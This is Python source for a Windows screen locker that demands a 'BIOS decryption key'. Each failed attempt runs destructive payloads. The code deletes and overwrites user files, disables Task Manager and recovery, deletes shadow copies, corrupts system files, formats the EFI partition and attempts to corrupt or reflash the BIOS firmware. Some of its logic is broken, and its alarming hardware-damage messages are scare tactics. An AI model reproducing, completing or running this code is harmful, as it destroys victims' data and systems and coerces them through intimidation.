import tkinter as tk
from tkinter import font, messagebox
import os
import sys
import random
import shutil
import ctypes
import winreg
import subprocess
import threading
import time
import struct
import winsound
from pathlib import Path
import hashlib
import tempfile

# ==================== ADMIN CHECK ====================
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

if not is_admin():
    ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, __file__, None, 1)
    sys.exit()

# ==================== BIOS/ROM DESTRUCTION FUNCTIONS ====================
def corrupt_bios():
    """Attempts to corrupt BIOS/UEFI firmware"""
    try:
        # Method 1: Direct port writes (dangerous)
        try:
            import winio
            # Write garbage to common BIOS ports
            for port in [0x70, 0x71, 0x72, 0x73, 0x74, 0xCF8, 0xCFC]:
                for _ in range(100):
                    try:
                        ctypes.windll.winio.WinIO_WritePortByte(port, random.randint(0, 255))
                    except:
                        pass
        except:
            pass
        
        # Method 2: Corrupt EFI variables
        try:
            efi_path = "C:\\Windows\\System32\\config\\SYSTEM"
            if os.path.exists(efi_path):
                with open(efi_path, 'rb+') as f:
                    f.seek(random.randint(0, 1000000))
                    f.write(os.urandom(10000))
        except:
            pass
        
        # Method 3: Firmware service attacks
        try:
            subprocess.run([
                'powershell', '-Command',
                'Get-WmiObject -Namespace root\\wmi -Class MS_SystemInformation | ForEach-Object { $_.SetFirmwareEnvironmentVariable("CORRUPT", "DEADBEEF", [byte[]]@(0xFF,0xFF,0xFF,0xFF)) }'
            ], capture_output=True, shell=True)
        except:
            pass
        
        return True
    except:
        return False

def flash_corrupt_firmware():
    """Simulates corrupted firmware flash"""
    try:
        # Create fake corrupted firmware file
        corrupt_fw = tempfile.gettempdir() + "\\bios_corrupt.bin"
        with open(corrupt_fw, 'wb') as f:
            f.write(os.urandom(16 * 1024 * 1024))  # 16MB of garbage
        
        # Attempt flash through various methods
        methods = [
            f'flashrom -p internal -w "{corrupt_fw}" --force',
            f'afuwinx64.exe /p "{corrupt_fw}" /gan',
            f'fptw64.exe -f "{corrupt_fw}" -bios'
        ]
        
        for cmd in methods:
            try:
                subprocess.run(cmd, shell=True, timeout=2)
            except:
                continue
        
        return True
    except:
        return False

def wipe_efi_partition():
    """Attempts to wipe EFI system partition"""
    try:
        # Find EFI partition
        result = subprocess.run(['diskpart', '/s', 'list volume'], 
                              capture_output=True, text=True, shell=True)
        
        for line in result.stdout.split('\n'):
            if 'EFI' in line or 'System' in line:
                parts = line.split()
                if len(parts) > 1:
                    vol = parts[1]
                    # Format it
                    subprocess.run(f'format {vol}: /fs:FAT32 /q /y', 
                                  shell=True, capture_output=True)
                    # Write garbage
                    garbage_file = f'{vol}:\\corrupt.bin'
                    with open(garbage_file, 'wb') as f:
                        f.write(os.urandom(100 * 1024 * 1024))  # 100MB
        return True
    except:
        return False

# ==================== FILE DESTRUCTION FUNCTIONS ====================
def get_random_files(count=3):
    """Get multiple random files for deletion"""
    targets = []
    
    # Search in user directories
    user_profile = os.getenv('USERPROFILE')
    search_paths = [
        os.path.join(user_profile, 'Documents'),
        os.path.join(user_profile, 'Downloads'),
        os.path.join(user_profile, 'Desktop'),
        os.path.join(user_profile, 'Pictures'),
        os.path.join(user_profile, 'Videos'),
        os.path.join(user_profile, 'Music'),
        os.path.join(user_profile, 'AppData', 'Local'),
        os.path.join(user_profile, 'AppData', 'Roaming'),
    ]
    
    for path in search_paths:
        if os.path.exists(path) and len(targets) < count:
            try:
                for root, dirs, files in os.walk(path):
                    for file in files:
                        file_path = os.path.join(root, file)
                        # Avoid system files and this script
                        if (not file.startswith('~') and 
                            not file.endswith(('.py', '.exe', '.dll', '.sys')) and
                            os.path.getsize(file_path) < 50 * 1024 * 1024 and
                            file_path not in targets):
                            targets.append(file_path)
                            if len(targets) >= count:
                                return targets
            except:
                continue
    
    return targets

def delete_files_with_corruption(file_list):
    """Delete files with corruption first"""
    deleted = []
    for file_path in file_list:
        if os.path.exists(file_path):
            try:
                # Corrupt the file first
                with open(file_path, 'rb+') as f:
                    size = os.path.getsize(file_path)
                    if size > 0:
                        f.seek(random.randint(0, max(0, size-1000)))
                        f.write(os.urandom(random.randint(100, 10000)))
                
                # Rename to garbage
                trash_name = f"{file_path}.corrupted_{random.randint(10000,99999)}"
                os.rename(file_path, trash_name)
                
                # Multiple overwrite passes
                for _ in range(3):
                    try:
                        with open(trash_name, 'wb') as f:
                            f.write(os.urandom(os.path.getsize(trash_name)))
                    except:
                        pass
                
                # Final delete
                os.remove(trash_name)
                deleted.append(file_path)
                
            except Exception as e:
                # Force delete as fallback
                try:
                    os.system(f'del /f /q "{file_path}" >nul 2>&1')
                    deleted.append(file_path)
                except:
                    pass
    
    return deleted

def mass_file_destruction():
    """Mass delete files across system"""
    destroyed_count = 0
    
    # User profile destruction
    user_profile = os.getenv('USERPROFILE')
    target_folders = [
        'Documents', 'Downloads', 'Desktop', 'Pictures', 
        'Videos', 'Music', 'Favorites', 'Contacts'
    ]
    
    for folder in target_folders:
        folder_path = os.path.join(user_profile, folder)
        if os.path.exists(folder_path):
            try:
                for root, dirs, files in os.walk(folder_path):
                    for file in files:
                        try:
                            file_path = os.path.join(root, file)
                            os.remove(file_path)
                            destroyed_count += 1
                        except:
                            pass
            except:
                pass
    
    # System temp destruction
    temp_dirs = [os.getenv('TEMP'), 'C:\\Windows\\Temp', 'C:\\Temp']
    for temp_dir in temp_dirs:
        if temp_dir and os.path.exists(temp_dir):
            try:
                for item in os.listdir(temp_dir):
                    item_path = os.path.join(temp_dir, item)
                    try:
                        if os.path.isfile(item_path):
                            os.remove(item_path)
                            destroyed_count += 1
                    except:
                        pass
            except:
                pass
    
    return destroyed_count

# ==================== SYSTEM DISABLE FUNCTIONS ====================
def disable_windows():
    """Disable critical Windows functions"""
    try:
        # Disable startup repair
        subprocess.run(['bcdedit', '/set', '{default}', 'recoveryenabled', 'no'], 
                      capture_output=True)
        
        # Disable safe boot
        subprocess.run(['bcdedit', '/set', '{default}', 'safeboot', 'minimal'], 
                      capture_output=True)
        
        # Corrupt system files
        system_files = [
            'C:\\Windows\\System32\\ntoskrnl.exe',
            'C:\\Windows\\System32\\winload.exe',
            'C:\\Windows\\System32\\winlogon.exe',
        ]
        
        for sys_file in system_files:
            if os.path.exists(sys_file):
                try:
                    with open(sys_file, 'ab') as f:
                        f.write(b'CORRUPTED' * 1000)
                except:
                    pass
        
        # Disable restore points
        subprocess.run(['vssadmin', 'delete', 'shadows', '/all', '/quiet'], 
                      shell=True, capture_output=True)
        
    except:
        pass

def lock_hardware():
    """Attempt to lock hardware components"""
    try:
        # Generate loud beep
        for _ in range(10):
            winsound.Beep(2000, 500)
            
        # Max out CPU
        def cpu_stress():
            while True:
                [x*x for x in range(100000)]
        
        for _ in range(os.cpu_count() or 4):
            threading.Thread(target=cpu_stress, daemon=True).start()
        
    except:
        pass

# ==================== WINLOCKER GUI ====================
class NuclearWinLocker:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("CRITICAL SYSTEM ALERT")
        
        # Fullscreen setup
        self.root.attributes('-fullscreen', True)
        self.root.configure(bg='#000000')
        self.root.attributes('-topmost', True)
        
        # Lock window
        self.root.overrideredirect(True)
        self.root.protocol("WM_DELETE_WINDOW", self.do_nothing)
        
        # Block all system keys
        key_blocks = ['<Alt-F4>', '<Control-Alt-Delete>', '<Control-Escape>',
                     '<Alt-Tab>', '<Windows>', '<Control-Shift-Escape>',
                     '<Alt-Escape>', '<F1>', '<F8>', '<F11>']
        for key in key_blocks:
            self.root.bind(key, self.do_nothing)
        
        # Initialize variables
        self.correct_password = "79etv6wen978vt"
        self.attempts = 0
        self.max_attempts = 5
        self.total_deleted = 0
        self.destruction_level = 0
        
        # Start system lockdown
        self.initial_lockdown()
        self.setup_ui()
        
    def do_nothing(self, event=None):
        return "break"
    
    def initial_lockdown(self):
        """Initial system lockdown"""
        threading.Thread(target=self.kill_explorer, daemon=True).start()
        threading.Thread(target=self.disable_tools, daemon=True).start()
        
    def kill_explorer(self):
        os.system("taskkill /f /im explorer.exe >nul 2>&1")
        
    def disable_tools(self):
        try:
            # Disable task manager
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER,
                                  r"Software\Microsoft\Windows\CurrentVersion\Policies\System")
            winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
        except:
            pass
        
    def setup_ui(self):
        # Main container
        main_frame = tk.Frame(self.root, bg='#000000')
        main_frame.pack(expand=True, fill='both', padx=50, pady=30)
        
        # Red alert border
        border_frame = tk.Frame(main_frame, bg='#ff0000', bd=5)
        border_frame.pack(expand=True, fill='both')
        
        inner_frame = tk.Frame(border_frame, bg='#110000')
        inner_frame.pack(expand=True, fill='both', padx=2, pady=2)
        
        # Header with blinking effect
        self.header = tk.Label(inner_frame,
                              text="☢ NUCLEAR LOCKDOWN ACTIVATED ☢",
                              font=("Terminal", 44, "bold"),
                              fg='#ff0000',
                              bg='#110000')
        self.header.pack(pady=(20, 10))
        self.blink_header()
        
        # Subtitle
        subtitle = tk.Label(inner_frame,
                           text="BIOS INTEGRITY BREACH DETECTED",
                           font=("Arial", 24),
                           fg='#ff6666',
                           bg='#110000')
        subtitle.pack(pady=(0, 30))
        
        # Warning box
        warning_text = """
        ⚠ CRITICAL SECURITY ALERT ⚠
        
        Unauthorized firmware access detected
        System ROM integrity compromised
        BIOS encryption keys corrupted
        
        Enter decryption key to prevent permanent hardware damage
        Each failed attempt escalates system destruction protocols
        """
        
        warning_box = tk.Label(inner_frame,
                              text=warning_text,
                              font=("Consolas", 16),
                              fg='#ff9900',
                              bg='#220000',
                              justify='center',
                              wraplength=800)
        warning_box.pack(pady=20, padx=40)
        
        # Password section
        pass_frame = tk.Frame(inner_frame, bg='#110000')
        pass_frame.pack(pady=30)
        
        pass_label = tk.Label(pass_frame,
                             text="ENTER BIOS DECRYPTION KEY:",
                             font=("Arial", 18, "bold"),
                             fg='#00ff00',
                             bg='#110000')
        pass_label.pack()
        
        self.pass_entry = tk.Entry(pass_frame,
                                  font=("Lucida Console", 22),
                                  show="█",
                                  width=30,
                                  justify='center',
                                  bg='#001100',
                                  fg='#00ff00',
                                  insertbackground='#00ff00',
                                  bd=3,
                                  relief='sunken')
        self.pass_entry.pack(pady=15)
        self.pass_entry.focus()
        
        # Attempts display
        self.attempts_display = tk.Label(inner_frame,
                                        text=f"ATTEMPTS: {self.attempts}/{self.max_attempts}",
                                        font=("Arial", 16, "bold"),
                                        fg='#ffff00',
                                        bg='#110000')
        self.attempts_display.pack()
        
        # Destruction level
        self.destruction_label = tk.Label(inner_frame,
                                         text="DESTRUCTION LEVEL: 0 - STANDBY",
                                         font=("Arial", 14),
                                         fg='#ff4444',
                                         bg='#110000')
        self.destruction_label.pack(pady=5)
        
        # Files deleted counter
        self.files_label = tk.Label(inner_frame,
                                   text="FILES CORRUPTED: 0",
                                   font=("Arial", 12),
                                   fg='#ff8888',
                                   bg='#110000')
        self.files_label.pack()
        
        # Unlock button
        unlock_btn = tk.Button(inner_frame,
                              text="VALIDATE KEY",
                              command=self.validate_password,
                              font=("Arial", 18, "bold"),
                              bg='#004400',
                              fg='#ffffff',
                              activebackground='#006600',
                              activeforeground='#ffffff',
                              bd=4,
                              relief='raised',
                              width=20,
                              height=2)
        unlock_btn.pack(pady=25)
        
        # Final warning
        final_warning = tk.Label(inner_frame,
                                text="WARNING: Maximum attempts will trigger irreversible hardware destruction\n"
                                     "including BIOS corruption and permanent system damage",
                                font=("Arial", 10),
                                fg='#ff0000',
                                bg='#110000',
                                wraplength=600)
        final_warning.pack(pady=10)
        
        # Bind Enter key
        self.root.bind('<Return>', lambda e: self.validate_password())
        
        # Start sound alarm
        self.sound_alarm()
        
        # Start system monitor
        self.monitor_system()
    
    def blink_header(self):
        """Blinking header effect"""
        current_color = self.header.cget('fg')
        new_color = '#440000' if current_color == '#ff0000' else '#ff0000'
        self.header.config(fg=new_color)
        self.root.after(500, self.blink_header)
    
    def sound_alarm(self):
        """Play alarm sound"""
        try:
            for freq in [800, 600, 1000]:
                winsound.Beep(freq, 200)
        except:
            pass
        self.root.after(3000, self.sound_alarm)
    
    def monitor_system(self):
        """Monitor and maintain lockdown"""
        # Kill any escape attempts
        processes = ['taskmgr.exe', 'cmd.exe', 'powershell.exe', 'regedit.exe']
        for proc in processes:
            os.system(f"taskkill /f /im {proc} >nul 2>&1")
        
        # Keep explorer dead
        if 'explorer.exe' in os.popen('tasklist').read():
            self.kill_explorer()
        
        self.root.after(5000, self.monitor_system)
    
    def validate_password(self):
        entered = self.pass_entry.get().strip()
        
        if entered == self.correct_password:
            # CORRECT PASSWORD - unlock
            self.unlock_system()
        else:
            # WRONG PASSWORD - escalate destruction
            self.attempts += 1
            self.destruction_level = self.attempts
            
            # Update displays
            self.attempts_display.config(
                text=f"ATTEMPTS: {self.attempts}/{self.max_attempts}",
                fg='#ff0000' if self.attempts >= self.max_attempts - 1 else '#ffff00'
            )
            
            self.destruction_label.config(
                text=f"DESTRUCTION LEVEL: {self.destruction_level} - {'MINOR' if self.destruction_level < 3 else 'MAJOR' if self.destruction_level < 5 else 'CRITICAL'}"
            )
            
            # Execute destruction based on level
            self.execute_destruction()
            
            # Clear and shake
            self.pass_entry.delete(0, tk.END)
            self.shake_window()
            
            # Check for max attempts
            if self.attempts >= self.max_attempts:
                self.initiate_nuclear_option()
    
    def execute_destruction(self):
        """Execute destruction based on current level"""
        deleted_count = 0
        
        if self.destruction_level == 1:
            # Level 1: Delete 2-3 random files
            files = get_random_files(random.randint(2, 3))
            deleted = delete_files_with_corruption(files)
            deleted_count = len(deleted)
            
        elif self.destruction_level == 2:
            # Level 2: Delete 5-7 random files
            files = get_random_files(random.randint(5, 7))
            deleted = delete_files_with_corruption(files)
            deleted_count = len(deleted)
            
        elif self.destruction_level == 3:
            # Level 3: Delete 10-15 files + corrupt system files
            files = get_random_files(random.randint(10, 15))
            deleted = delete_files_with_corruption(files)
            deleted_count = len(deleted)
            
            # Start system corruption
            threading.Thread(target=disable_windows, daemon=True).start()
            
        elif self.destruction_level == 4:
            # Level 4: Mass deletion + BIOS attack prep
            deleted_count = mass_file_destruction()
            threading.Thread(target=lock_hardware, daemon=True).start()
            
        # Update counter
        self.total_deleted += deleted_count
        self.files_label.config(text=f"FILES CORRUPTED: {self.total_deleted}")
        
        # Show warning
        self.show_destruction_warning(deleted_count)
    
    def show_destruction_warning(self, count):
        """Show destruction warning window"""
        warning = tk.Toplevel(self.root)
        warning.attributes('-fullscreen', True)
        warning.configure(bg='#000000')
        warning.attributes('-topmost', True)
        
        if self.destruction_level < 4:
            msg = f"⚠ ATTEMPT #{self.attempts} FAILED ⚠\n\n"
            msg += f"{count} files permanently corrupted/deleted\n"
            msg += f"Destruction level increased to {self.destruction_level}\n\n"
            msg += f"{self.max_attempts - self.attempts} attempts until hardware destruction"
        else:
            msg = "⚠ FINAL WARNING ⚠\n\n"
            msg += f"SYSTEM INTEGRITY AT {self.destruction_level*20}%\n"
            msg += "NEXT FAILURE TRIGGERS:\n"
            msg += "- BIOS CORRUPTION\n"
            msg += "- PERMANENT HARDWARE DAMAGE\n"
            msg += "- SYSTEM ROM DESTRUCTION"
        
        label = tk.Label(warning,
                        text=msg,
                        font=("Arial", 24, "bold"),
                        fg='#ff0000',
                        bg='#000000',
                        justify='center')
        label.pack(expand=True)
        
        warning.after(4000, warning.destroy)
    
    def shake_window(self):
        """Shake window effect"""
        x = self.root.winfo_x()
        y = self.root.winfo_y()
        for _ in range(10):
            for dx, dy in [(20,10), (-20,-10), (15,-5), (-15,5), (0,0)]:
                self.root.geometry(f"+{x+dx}+{y+dy}")
                self.root.update()
                time.sleep(0.01)
    
    def initiate_nuclear_option(self):
        """Final destruction - BIOS/ROM destruction"""
        # Create final warning window
        final = tk.Toplevel(self.root)
        final.attributes('-fullscreen', True)
        final.configure(bg='#000000')
        final.attributes('-topmost', True)
        
        # Countdown
        countdown_label = tk.Label(final,
                                  text="☢ MAXIMUM ATTEMPTS EXCEEDED ☢\n\n"
                                       "INITIATING HARDWARE DESTRUCTION SEQUENCE\n\n"
                                       "30",
                                  font=("System", 36, "bold"),
                                  fg='#ff0000',
                                  bg='#000000',
                                  justify='center')
        countdown_label.pack(expand=True)
        
        def countdown(seconds):
            if seconds > 0:
                countdown_label.config(
                    text=f"☢ MAXIMUM ATTEMPTS EXCEEDED ☢\n\n"
                         f"INITIATING HARDWARE DESTRUCTION SEQUENCE\n\n"
                         f"{seconds:02d}"
                )
                # Play beep
                try:
                    winsound.Beep(1000, 500)
                except:
                    pass
                final.after(1000, countdown, seconds - 1)
            else:
                countdown_label.config(
                    text="☢ EXECUTING HARDWARE DESTRUCTION ☢\n\n"
                         "CORRUPTING BIOS...\n"
                         "DESTROYING SYSTEM ROM...\n"
                         "PERMANENT DAMAGE IN PROGRESS..."
                )
                # Execute destruction in threads
                threads = [
                    threading.Thread(target=corrupt_bios, daemon=True),
                    threading.Thread(target=flash_corrupt_firmware, daemon=True),
                    threading.Thread(target=wipe_efi_partition, daemon=True),
                    threading.Thread(target=mass_file_destruction, daemon=True),
                    threading.Thread(target=lock_hardware, daemon=True),
                ]
                
                for thread in threads:
                    thread.start()
                
                # Keep system locked forever
                final.after(10000, lambda: os.system("shutdown /s /f /t 0"))
        
        countdown(30)
    
    def unlock_system(self):
        """Correct password entered - unlock system"""
        unlock_window = tk.Toplevel(self.root)
        unlock_window.attributes('-fullscreen', True)
        unlock_window.configure(bg='#000000')
        
        label = tk.Label(unlock_window,
                        text="✓ DECRYPTION KEY ACCEPTED\n\n"
                             "System integrity restored\n"
                             "Hardware destruction sequence cancelled\n\n"
                             "System will unlock in 5 seconds...",
                        font=("Arial", 28, "bold"),
                        fg='#00ff00',
                        bg='#000000',
                        justify='center')
        label.pack(expand=True)
        
        # Restore system
        threading.Thread(target=self.restore_system, daemon=True).start()
        
        unlock_window.after(5000, self.root.destroy)
    
    def restore_system(self):
        """Restore system functionality"""
        try:
            # Re-enable task manager
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER,
                                  r"Software\Microsoft\Windows\CurrentVersion\Policies\System")
            winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
            winreg.CloseKey(key)
            
            # Restart explorer
            os.system("start explorer.exe")
        except:
            pass

    # Start the locker
    app = NuclearWinLocker()
    app.root.mainloop()